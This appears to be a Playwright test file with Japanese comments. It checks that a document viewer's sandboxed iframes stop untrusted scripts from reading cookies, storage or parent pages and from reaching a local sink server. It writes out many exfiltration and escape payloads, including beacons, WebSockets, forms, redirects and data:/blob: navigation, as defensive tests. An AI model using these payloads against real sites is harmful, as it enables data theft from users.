import { createServer } from "node:http";
import type { AddressInfo } from "node:net";
import { expect, type Frame, type Page, test } from "@playwright/test";
import { moveTo, talkIn, talkPath } from "./support/element-talk.ts";
import { humanLine, listOf, newWorld, pushLines, serveLocal } from "./support/local-server.ts";
import { signIn, stubNetwork } from "./support/network.ts";

// 共有文書の「動かす」の隔離（docs/nd-factory/shared-documents.md の「隔離の形」の表。不変条件 I42）。
// 外へ届いたかは、本物のサーバーに来た要求で数える。ブラウザーの手前の差し替えでは、WebSocket と先読みを見落とす

const PROJECT = "prj_01935b4e-7c2a-7d10-8f3e-00000000a011";
const DOCUMENT = "doc_01935b4e-7c2a-7d10-8f3e-00000000c001";
const COMMIT = "a".repeat(40);
const TITLE = "2 案の比較";
// フロントの Cookie とストレージに置く、読まれてはならない値
const SECRET = "nd-e2e-value";

let sink: { url: string; hits: string[]; close: () => void };

test.beforeEach(async () => {
  const hits: string[] = [];
  const server = createServer((request, response) => {
    hits.push(`${request.method} ${request.url}`);
    response.setHeader("access-control-allow-origin", "*").end();
  });
  server.on("upgrade", (request, socket) => {
    hits.push(`upgrade ${request.url}`);
    socket.destroy();
  });
  await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
  sink = { url: `http://127.0.0.1:${(server.address() as AddressInfo).port}`, hits, close: () => void (server.closeAllConnections(), server.close()) };
});
test.afterEach(() => sink.close());

// 文書の中から攻めるスクリプト。始めに、動いたことをフロントへ知らせる
const attackOf = (script: string) => `const E = ${JSON.stringify(sink.url)};
const add = (tag, props) => { const element = document.createElement(tag); Object.assign(element, props); document.body.append(element); return element; };
top.postMessage("ran", "*");
(async () => { ${script} })();`;

// 開くとすぐ script が動く文書を、止めた表示で開く。markup は文書の終わりに足す HTML
async function open(page: Page, script: string, markup = "", title = TITLE) {
  const shared = { project_id: PROJECT, repository: "acme/shared-documents", commit: COMMIT };
  const path = `${PROJECT}/${DOCUMENT}/index.html`;
  const at = "2026-01-02T03:04:05.000Z";
  const text = `<!doctype html><html><head><title>${title}</title></head><body><h1>${title}</h1><p id="out">止まっています</p>${markup}<script>
${attackOf(script)}
</script></body></html>`;
  const world = newWorld({
    replies: {
      "feature_flags.get": { ok: true, item: { flags: [{ name: "element_pick", on: true }] } },
      "documents.list": listOf([{ ...shared, branch: "main", committed_at: at, pull_request: null, documents: [], outline_errors: [], truncated: false, untitled: 0, private: true }]),
      "documents.get": { ok: true, item: { ...shared, path, format: "html", text, title, updated_at: at } },
      "documents.history": { ok: true, item: { ...shared, document_id: DOCUMENT, versions: [{ commit: COMMIT, committed_at: at, deleted: false }] } },
    },
  });
  // 要素を選べるのは、同じプロジェクトの会話を開いているときだけ
  talkIn(world, PROJECT);
  pushLines(world, [humanLine(1)]);
  await stubNetwork(page, { loginReady: true, finishLogin: true });
  await serveLocal(page, world);
  await signIn(page, talkPath);
  await expect(page.getByRole("main")).toContainText("発言 1");
  await moveTo(page, `/p/${PROJECT}/docs?doc=${DOCUMENT}`);
  const still = page.frameLocator("iframe.nd-docs-html");
  await expect(still.getByRole("heading", { name: title })).toBeVisible();
  return { still, live: still.frameLocator("iframe") };
}

const run = (page: Page) => page.getByRole("button", { name: "動かす" }).click();

// 枠を何度も作り直すので、間を空けずに確かめる
const QUICK = { intervals: [20] };

/** 二重の枠の内側 */
const innerOf = (page: Page) => page.frames().find((frame) => frame.parentFrame()?.parentFrame() === page.mainFrame());

// 選び始め、選ぶ部品が受けるまで待つ
async function startPicking(page: Page): Promise<Frame> {
  await page.getByRole("button", { name: "要素を選ぶ" }).click();
  await expect(page.getByText("直してほしい所を押してください")).toBeVisible();
  const inner = () => innerOf(page);
  await expect.poll(() => inner()?.evaluate(() => document.readyState).catch(() => null), QUICK).toBe("complete");
  // 読み込めた知らせがフロントに届き、始める合図が枠に戻る
  await page.evaluate(() => new Promise((resolve) => setTimeout(resolve)));
  await inner()!.evaluate(() => new Promise((resolve) => setTimeout(resolve)));
  return inner()!;
}

const cancelPicking = (page: Page) => page.getByRole("button", { name: "キャンセル" }).click();
const stopRunning = (page: Page) => page.getByRole("button", { name: "止める" }).click();

// 選んでいる間の枠（docs/nd-factory/element-pick.md の「枠との受け渡し」の表）。start は選び始めた枠を返し、stop は止めたまま読む枠へ戻す
const PICKING: Record<string, { start: (page: Page) => Promise<Frame>; stop: (page: Page) => Promise<void> }> = {
  "止めたまま選ぶ枠": { start: startPicking, stop: cancelPicking },
  "動かしながら選ぶ枠": {
    start: async (page) => {
      await run(page);
      await expect(page.getByText("動いています")).toBeVisible();
      return startPicking(page);
    },
    stop: async (page) => {
      await cancelPicking(page);
      await stopRunning(page);
    },
  },
};

test("押すまでスクリプトは動かず、押した間だけ動く。文書の名前と「動いています」を、送っても枠の上に出す", async ({ page }) => {
  const { still, live } = await open(page, `add("button", { textContent: "切り替え", onclick: () => { document.getElementById("out").textContent = "案 B"; } });`);
  await expect(still.locator("#out")).toHaveText("止まっています");
  await expect(page.getByText("書いた人を信用できるときだけ")).toBeVisible();
  await run(page);
  await live.getByRole("button", { name: "切り替え" }).click();
  await expect(live.locator("#out")).toHaveText("案 B");
  const bar = page.getByText(`「${TITLE}」が動いています`);
  await page.evaluate(() => (document.querySelector(".nd-panels .nd-body") ?? window).scrollTo(0, (document.querySelector(".nd-panels .nd-body") ?? document.documentElement).scrollHeight));
  await expect(bar).toBeInViewport({ ratio: 1 });
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)).toBe(true);
  await page.getByRole("button", { name: "止める" }).click();
  await expect(still.locator("#out")).toHaveText("止まっています");
});

test("スマートフォンの幅で題が長くても、留めた帯は題を 1 行に縮め、文書を隠さない", async ({ page }) => {
  await page.setViewportSize({ width: 360, height: 780 });
  const title = "配送の遅れを減らす 2 つの案の比較 — 費用と日数の見積もり（見本）";
  await open(page, "", "", title);
  await run(page);
  const status = page.getByText(`「${title}」が動いています`);
  await expect(status).toBeVisible();
  const bar = page.locator(".nd-docs-live");
  await expect(bar.getByRole("button", { name: "止める" })).toBeInViewport({ ratio: 1 });
  // 1 行の文と 1 段のボタンの高さ。直す前は 300px を超えていた
  expect((await bar.boundingBox())!.height).toBeLessThan(120);
  // 縮めるのは題だけで、「動いています」は帯の中に残る
  const [end, edge] = await status.evaluate((element) => {
    const range = document.createRange();
    range.selectNodeContents(element.lastChild!);
    return [range.getBoundingClientRect().right, element.closest(".nd-docs-live")!.getBoundingClientRect().right];
  });
  expect(end).toBeLessThanOrEqual(edge);
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)).toBe(true);
});

// 届いてはならない所を順に試し、届いた所の名前を #reached に書く
const REACH = `const tries = {
  cookie: () => document.cookie || Promise.reject(new Error("空")),
  localStorage: () => localStorage.length,
  sessionStorage: () => sessionStorage.length,
  indexedDB: () => new Promise((resolve, reject) => { const request = indexedDB.open("x"); request.onsuccess = resolve; request.onerror = reject; }),
  caches: () => caches.keys(),
  serviceWorker: () => navigator.serviceWorker.getRegistrations(),
  parent: () => parent.document.title,
  top: () => top.document.title,
  api: () => fetch("https://api.example.com/v1/projects/list", { method: "POST", body: "[]", mode: "no-cors", credentials: "include" }),
};
const reached = [];
for (const [name, attempt] of Object.entries(tries)) { try { await attempt(); reached.push(name); } catch {} }
add("output", { id: "reached", textContent: JSON.stringify(reached) });`;

const READING = "読み取り";

const placeSecret = (page: Page) =>
  page.evaluate((value) => {
    document.cookie = `nd-e2e=${value}`;
    localStorage.setItem("nd-e2e", value);
  }, SECRET);

const ATTACKS: Record<string, string> = {
  "読み込みと送信": `navigator.sendBeacon(E + "/beacon"); new Image().src = E + "/image"; fetch(E + "/fetch", { mode: "no-cors" }).catch(() => {}); import(E + "/import").catch(() => {});
try { new WebSocket(E.replace("http", "ws") + "/socket"); } catch {} try { new EventSource(E + "/events"); } catch {}
try { new Worker(URL.createObjectURL(new Blob(["fetch('" + E + "/worker', { mode: 'no-cors' })"]))); } catch {}
for (const rel of ["stylesheet", "prefetch", "preload", "preconnect", "icon", "manifest"]) add("link", { rel, as: "image", href: E + "/link-" + rel });
for (const tag of ["script", "iframe", "embed", "video"]) add(tag, { src: E + "/" + tag }); add("object", { data: E + "/object" });
add("style", { textContent: "@import url(" + E + "/import.css); body { background: url(" + E + "/background); }" });`,
  "フォーム": `add("form", { action: E + "/form" }).submit();`,
  "中に作った枠": `add("iframe", { srcdoc: "<script>fetch('" + E + "/nested', { mode: 'no-cors' }).catch(() => {}); location = '" + E + "/nested-move'<" + "/script>" });`,
  "新しい窓": `window.open(E + "/open"); add("a", { href: E + "/blank", target: "_blank" }).click();`,
  "ページの移動": `try { top.location = E + "/top"; } catch {} add("a", { href: E + "/link-top", target: "_top" }).click();`,
  "外の枠の移動": `try { parent.location = E + "/parent"; } catch {} add("a", { href: E + "/link-parent", target: "_parent" }).click();`,
  "枠ごとの移動": `location = E + "/self?" + encodeURIComponent(document.body.textContent);`,
  "リンクでの移動": `add("a", { href: E + "/link-self", ping: E + "/ping" }).click();`,
  "ダウンロード": `add("a", { href: E + "/download", download: "x" }).click();`,
  "meta refresh": `const meta = document.createElement("meta"); meta.httpEquiv = "refresh"; meta.content = "0;url=" + E + "/refresh"; document.head.append(meta);`,
  "data: を挟んだ移動": `location = "data:text/html,<script>location='" + E + "/data'<" + "/script>";`,
  "blob: を挟んだ移動": `location = URL.createObjectURL(new Blob(["<script>location='" + E + "/blob'<" + "/script>"], { type: "text/html" }));`,
  "文書の書き換え": `document.open(); document.write("<script>location='" + E + "/write'<" + "/script>"); document.close();`,
};

// 文書のスクリプトに、名前で選んで動かせる試みを置く。1 つずつ、枠を作り直して動かす。前の試みで枠が移ると、後の試みが動かない
const attacksOf = () => `window.attacks = {${Object.entries({ ...ATTACKS, [READING]: REACH }).map(([name, script]) => `${JSON.stringify(name)}: () => { ${attackOf(script)} }`).join(",\n")}};`;

/** 試みを 1 つずつ動かし、どれも外へ届かず、窓も URL も変わらないことを見る。startIn は枠を新しくして返し、stop は枠を片付ける */
async function expectContained(page: Page, startIn: () => Promise<Frame>, attack: (inner: Frame, name: string) => Promise<unknown>, stop: () => Promise<void>): Promise<void> {
  const url = page.url();
  for (const name of Object.keys(ATTACKS)) {
    const inner = await startIn();
    // 試みのスクリプトが動かないまま通らないよう、動き始めた知らせを待つ。攻めるより先に、受ける用意を済ませる
    const seen = await page.evaluateHandle(() => {
      const ran: string[] = [];
      window.addEventListener("message", (event) => event.data === "ran" && ran.push(event.data));
      return ran;
    });
    // 枠を書き換える試みでは、答えが返らないことがある
    attack(inner, name).catch(() => {});
    await expect.poll(() => seen.jsonValue(), { ...QUICK, message: name }).toEqual(["ran"]);
    // 届くなら 0.1 秒ほどで来る。何も来ないことは、短い間を置いて見るほかに無い。遅れて届いた分も、次の試みと終わりで見つかる
    await page.waitForTimeout(300);
    expect(sink.hits, name).toEqual([]);
    expect(page.context().pages(), name).toHaveLength(1);
    expect(page.url(), name).toBe(url);
    await stop();
  }
  await page.waitForTimeout(700);
  expect(sink.hits).toEqual([]);
}

test("動かした文書から、Cookie・ストレージ・親のページ・API を読めず、どの試みでも外へ届かない", async ({ page }) => {
  test.setTimeout(60_000);
  // フロントも読み込みの続きと定期の読み直しで API を呼ぶので、呼び出しの件数でなく、枠の中から出た要求だけを見る
  const fromFrames: string[] = [];
  page.on("request", (request) => {
    if (request.url().startsWith("https://api.example.com/") && request.frame() !== page.mainFrame()) fromFrames.push(request.url());
  });
  const { live } = await open(page, "", `<script>${attacksOf()}</script>`);
  await placeSecret(page);
  const startIn = async () => {
    await run(page);
    await expect.poll(() => innerOf(page)?.evaluate(() => "attacks" in window && document.readyState === "complete").catch(() => false), QUICK).toBe(true);
    return innerOf(page)!;
  };
  const attack = (inner: Frame, name: string) => inner.evaluate((key) => (window as unknown as { attacks: Record<string, () => void> }).attacks[key]!(), name);
  await attack(await startIn(), READING);
  await expect(live.locator("#reached")).toHaveText("[]");
  expect(fromFrames).toEqual([]);
  // 読まれてはならない値が、フロントには確かにある
  expect(await page.evaluate(() => [document.cookie, localStorage.getItem("nd-e2e")].join())).toContain(SECRET);
  await stopRunning(page);

  await expectContained(page, startIn, attack, async () => {
    await expect(page.getByText("動いています")).toBeVisible();
    await stopRunning(page);
  });
});

test("外の枠が無ければ、枠ごとの移動は外へ届く（上の確かめが届いたものを見つけられる）", async ({ page }) => {
  await open(page, ATTACKS["枠ごとの移動"]!);
  await run(page);
  await page.locator("iframe.nd-docs-html").evaluate((outer: HTMLIFrameElement) => {
    const inner = new DOMParser().parseFromString(outer.srcdoc, "text/html").querySelector("iframe")!;
    outer.srcdoc = inner.srcdoc;
  });
  await expect.poll(() => sink.hits.length).toBeGreaterThan(0);
});

for (const [place, { start, stop }] of Object.entries(PICKING)) {
  // 選んでいる間に枠の中でスクリプトが動いたとして、中から攻める。止めたまま選ぶ枠では、CSP が破られた場合に当たる
  test(`${place}から、Cookie・ストレージ・親のページ・API を読めず、どの試みでも外へ届かない`, async ({ page }) => {
    test.setTimeout(60_000);
    const { live } = await open(page, "");
    await placeSecret(page);
    await (await start(page)).evaluate(attackOf(REACH));
    await expect(live.locator("#reached")).toHaveText("[]");
    await stop(page);

    const attack = (inner: Frame, name: string) => inner.evaluate(attackOf(ATTACKS[name]!));
    await expectContained(page, () => start(page), attack, () => stop(page));
  });
}

// 枠から届いた、選んだ要素の値を控える
async function recordPicks(page: Page) {
  await page.evaluate(() => {
    const picks: unknown[] = [];
    Object.assign(window, { picks });
    window.addEventListener("message", (event) => event.data?.kind === "picked" && picks.push(event.data));
  });
  return () => page.evaluate(() => (window as unknown as { picks: { selector: string; text: string }[] }).picks.at(-1));
}

test("止めたまま選んでも、文書のスクリプトとイベントの属性が動かず、押したリンクも開かない", async ({ page, context }) => {
  const mark = (name: string) => `document.getElementById('out').textContent = '${name}'`;
  const { still, live } = await open(
    page,
    `document.getElementById("out").textContent = "動いた";`,
    `<meta http-equiv="refresh" content="0;url=${sink.url}/refresh"><img src="data:," onerror="${mark("error")}"><svg onload="${mark("load")}" width="1" height="1"></svg>
<input autofocus onfocus="${mark("focus")}"><button onclick="${mark("click")}" onpointerdown="${mark("down")}">押す所</button><a href="${sink.url}/link" target="_blank">外へ</a><a href="javascript:${mark("link")}">式</a>`,
  );
  const messages = await page.evaluateHandle(() => {
    const seen: unknown[] = [];
    window.addEventListener("message", (event) => event.data === "ran" && seen.push(event.data));
    return seen;
  });
  await startPicking(page);
  for (const name of ["押す所", "外へ", "式"]) {
    await live.getByText(name, { exact: true }).click();
    await expect(page.getByText(`「${name}」`)).toBeVisible();
  }
  await expect(live.locator("#out")).toHaveText("止まっています");
  expect(await messages.jsonValue()).toEqual([]);
  expect(sink.hits).toEqual([]);
  expect(context.pages()).toHaveLength(1);
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)).toBe(true);
  await expect(page.getByRole("button", { name: "キャンセル" })).toBeInViewport({ ratio: 1 });
  await page.getByRole("button", { name: "キャンセル" }).click();
  await expect(still.getByRole("button", { name: "押す所" })).toBeVisible();
  await expect(page.getByRole("button", { name: "要素を選ぶ" })).toBeFocused();
});

test("動かして出した状態のまま選べる。選ぶ間は押しても文書が動かず、やめるとまた動く", async ({ page }) => {
  const { live } = await open(
    page,
    `let count = 0;
document.getElementById("open").onclick = () => { document.getElementById("dialog").showModal(); };
document.getElementById("go").onclick = () => { document.getElementById("out").textContent = "押した " + (count += 1); };`,
    `<button id="open">開く</button><dialog id="dialog"><p>お届け先</p><textarea aria-label="メモ"></textarea><button id="go">確定する</button></dialog>`,
  );
  await run(page);
  await live.getByRole("button", { name: "開く" }).click();
  await live.getByRole("textbox", { name: "メモ" }).fill("打ち込んだ秘密");
  const lastPick = await recordPicks(page);
  await startPicking(page);
  await live.getByText("確定する").click();
  await expect(page.getByText("「確定する」")).toBeVisible();
  await expect(live.locator("#out")).toHaveText("止まっています");
  // 入力欄は読み上げの名前で示し、打ち込まれた値は送らない
  await live.getByRole("textbox", { name: "メモ" }).click();
  await expect(page.getByText("「メモ」")).toBeVisible();
  expect(JSON.stringify(await lastPick())).not.toContain("秘密");
  await page.getByRole("button", { name: "キャンセル" }).click();
  await live.getByRole("button", { name: "確定する" }).click();
  await expect(live.locator("#out")).toHaveText("押した 1");
});

test("「広げる」と「戻す」、矢印のキーで選ぶ所を移り、Esc でやめる", async ({ page, browserName }) => {
  const { live } = await open(page, "", `<section id="cart"><p>青いマグ</p><p>赤い皿</p></section>`);
  const lastPick = await recordPicks(page);
  await startPicking(page);
  // 押さなくても、キーボードだけで選び始められる。WebKit は、もう一度 Tab を押すと枠の中へ入る
  if (browserName === "webkit") await page.keyboard.press("Tab");
  await page.keyboard.press("ArrowDown");
  await expect(page.getByText(`「${TITLE}」`)).toBeVisible();
  await live.getByText("青いマグ").click();
  await expect(page.getByText("「青いマグ」")).toBeVisible();
  await expect(page.getByRole("button", { name: "戻す" })).toBeDisabled();
  await page.getByRole("button", { name: "広げる" }).click();
  await expect(page.getByText("「青いマグ 赤い皿」")).toBeVisible();
  expect(await lastPick()).toMatchObject({ selector: "#cart" });
  await page.getByRole("button", { name: "戻す" }).click();
  await expect(page.getByText("「青いマグ」")).toBeVisible();
  await live.getByText("青いマグ").click();
  await page.keyboard.press("ArrowRight");
  await expect(page.getByText("「赤い皿」")).toBeVisible();
  await page.keyboard.press("Escape");
  await expect(page.getByRole("button", { name: "キャンセル" })).toHaveCount(0);
  await expect(page.getByRole("button", { name: "要素を選ぶ" })).toBeFocused();
});

test("渡す前に外す要素がある文書では、セレクターと一緒に見えている文を渡し、ずれた場所を見分けられる", async ({ page }) => {
  const markup = `<section id="cart"><iframe title="外す枠"></iframe><div>一つ目</div><div>二つ目</div></section>`;
  const { live } = await open(page, "", markup);
  const lastPick = await recordPicks(page);
  await startPicking(page);
  await live.getByText("二つ目").click();
  await expect(page.getByText("「二つ目」")).toBeVisible();
  const pick = (await lastPick())!;
  expect(pick.text).toBe("二つ目");
  expect(await live.locator(pick.selector).textContent()).toBe(pick.text);
});
